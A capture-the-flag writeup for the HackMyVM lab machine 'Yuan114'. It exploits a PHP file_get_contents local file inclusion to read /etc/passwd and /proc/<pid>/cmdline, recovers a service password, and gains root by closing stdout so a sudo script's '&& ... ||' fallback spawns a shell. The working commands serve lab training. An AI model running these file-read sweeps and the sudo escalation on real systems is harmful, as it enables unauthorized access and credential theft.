# Yuan114 - HackMyVM Writeup

**Platform:** HackMyVM
**Target OS:** Debian
**Attacker:** EndeavourOS, VirtualBox host-only network

---

## recon

```bash
rustscan -a 172.16.63.130 --ulimit 3000 -- -sV -sC
```
```
22/tcp open  ssh   OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
80/tcp open  http  Apache httpd 2.4.62 ((Debian))
```

tight surface, just ssh and http. ssh needs creds to be useful so it's the exit door, not the way in, everything early happens on port 80. the site itself is a "Welcome to Maze-sec" landing page, some chinese flavour text, nothing interactive, confirmed via page source and the network tab. no client side attack surface here.

---

## web enum

apache + php is the obvious guess, so fuzzed filenames with a few extensions and watched for both 200 and 500 (a file-read script fed no input tends to crash with a 500):

```bash
ffuf -u http://172.16.63.130/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -e .php,.html,.txt -mc 200,500
```
```
file.php     [Status: 500, Size: 0]
index.html   [Status: 200, Size: 615]
```

`file.php` coming back 500 with an empty body is the actual signal, the page exists, its server side code crashed, almost certainly because it read a param that was never supplied.

first instinct was to grab an lfi payload straight off payloadsallthethings using `?page=`, which just kept 500ing. that wasnt the wrapper failing, the script never got any input because the real param isnt `page` at all. cheatsheets give you payload syntax, not the app's actual param name, that part you have to find yourself.

fuzzed the param name directly against a known-good value, hiding the misses:
```bash
ffuf -u 'http://172.16.63.130/file.php?FUZZ=/etc/passwd' \
     -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fc 500
```
survivor: `file`.

---

## confirming the lfi

```bash
curl 'http://172.16.63.130/file.php?file=/etc/passwd'
```
```
root:x:0:0:root:/root:/bin/bash
...
welcome:x:1000:1000:,,,:/home/welcome:/bin/bash
```

`welcome` is the target user. before pushing further i wanted to know what kind of file-read this actually was, so read `file.php`'s own source with a filter wrapper:
```bash
curl -s 'http://172.16.63.130/file.php?file=php://filter/convert.base64-encode/resource=file.php' | base64 -d
```
```php
<?php
$file = $_GET['file'];
echo file_get_contents($file);
?>
```

it's `file_get_contents()`, not `include`/`require`. read-only, no log poisoning or wrapper-to-rce angle here. so the actual question becomes "what's worth reading," not "how do i get code exec."

---

## credential leak via /proc

with a read-only primitive, `/proc/<pid>/cmdline` is the highest value target, it exposes a running process's full command line including args, and services sometimes get launched with secrets passed straight in as flags.

```bash
for i in $(seq 1 1000); do
  curl -s "http://172.16.63.130/file.php?file=/proc/$i/cmdline" | tr '\0' ' '; echo
done
```

eyeballing the raw output i only noticed `/sbin/init` and figured the sweep had failed, even briefly went down a rabbit hole on the 1.65mb `/sbin/init` binary like it mattered. the actual hit was already in there the whole time, just buried under a wall of blank lines (kernel threads have empty cmdlines, so `tr '\0' ' '` prints nothing for them). filtering the empties surfaced it immediately:
```bash
awk 'NF' proc-cmdline.txt | sort -u
```
strip the noise at capture time, not after you've already scrolled past the answer. a blank-heavy sweep hides real hits, dont conclude it came up empty until you've actually filtered it.

that surfaced the service's cmdline, leaking its login on port 8080:
```
service --user welcome --password <recovered> --host localhost --port 8080 infinity
```
real ssh credential.

---

## foothold

```bash
ssh welcome@172.16.63.130
cat user.txt
# flag{user-210f652e7e3b7e7359e523ef04e96295}
```
shell came from ssh, not a webshell, the web bug was purely the credential-leak vector, nothing more.

---

## privilege escalation - sudo script logic flaw

```bash
sudo -l
# (ALL) NOPASSWD: /opt/read.sh
# (ALL) NOPASSWD: /opt/short.sh
```

`read.sh` is a decoy, it reads root.txt, waits for you to guess it on stdin, and only ever answers y/n, running it as welcome just throws permission denied. the real target is `short.sh`:
```bash
#!/bin/bash
PATH=/usr/bin
My_guess=$RANDOM
[ "$1" != "$My_guess" ] && echo "Nop" || bash -i
```

### the flaw

`A && B || C` reads like if/else in your head but bash evaluates left to right and each operator only judges the exit code of whatever ran right before it. when A (the guess check) succeeds, meaning the guess was wrong, B runs, and the trailing `|| C` is now judging B (the `echo`), not A. so if `echo` can be made to fail, `bash -i` fires regardless of the guess.

`echo` writes to stdout, which is inherited from whatever launched it. close stdout at launch and the script's internal `echo` fails with a write error, tripping the `|| bash -i` fallback.

tried a few wrong angles before this clicked: tried `nano`-editing short.sh (permission denied), typed my own `&& echo || bash -i` chains straight into the terminal, and just ran `bash /opt/short.sh` directly, which only ever executes as welcome, never root. none of that is the exploit. you never touch the script, the flaw's already sitting there. you have to run it through sudo so the spawned shell is actually root, and you dont break `echo` by editing anything, you just remove what it needs (an open stdout) from outside, before it even starts.

### the exploit

```bash
sudo /opt/short.sh break >&-
# /opt/short.sh: line 6: echo: write error: Bad file descriptor
exec 1>&2        # reattach output onto stderr
id
# uid=0(root) gid=0(root) groups=0(root)
```
`break` is a throwaway `$1`, its value doesnt matter. `>&-` closes stdout for the launched process, the script's `echo "Nop"` fails, `|| bash -i` fires as root. the root shell starts out "blind" since its stdout is closed too, `exec 1>&2` gets output back.

```bash
cat root.txt
# flag{root-c3dbe270140775bb9fc6eaa2559f914f}
```

---

## full chain summary

| stage | vector |
|---|---|
| recon | tight surface, ssh + http only, web is the way in |
| web enum | 500 on `file.php` with no query string, empty body = missing param, not a broken payload |
| foothold vector | `file_get_contents()` lfi, read-only, no rce path |
| cred leak | `/proc/<pid>/cmdline` leaking a service's launch args, password included |
| foothold | ssh as welcome (user flag) |
| privesc | `A && B \|\| C` short-circuit flaw in a NOPASSWD sudo script, closed stdout breaks the middle `echo`, fallback shell runs as root |

---

## lessons learned

- read the 500 as a signal. an empty-body 500 on a file-read endpoint usually means "you didnt give me the input i expected," go find the real param instead of assuming your payload's wrong.
- discover param names, dont guess them. cheatsheets give you payload syntax, the app's actual `$_GET` key is app-specific.
- know your lfi variant. `file_get_contents` is read-only, stop hunting for rce and start reading secrets instead (`/proc`, configs, keys).
- filter `/proc` sweeps at capture time, not after. kernel threads print blank cmdlines, a real hit can hide in a wall of empty lines. pipe through `awk 'NF' | sort -u` immediately instead of eyeballing raw output and calling it a dead end.
- `A && B || C` is not if/else. the `||` judges the middle command's exit code, not the first one. break the middle command and the fallback runs unconditionally.
- attack the environment, not the file. couldnt edit the sudo script, didnt need to. controlling stdout at launch was the whole exploit.
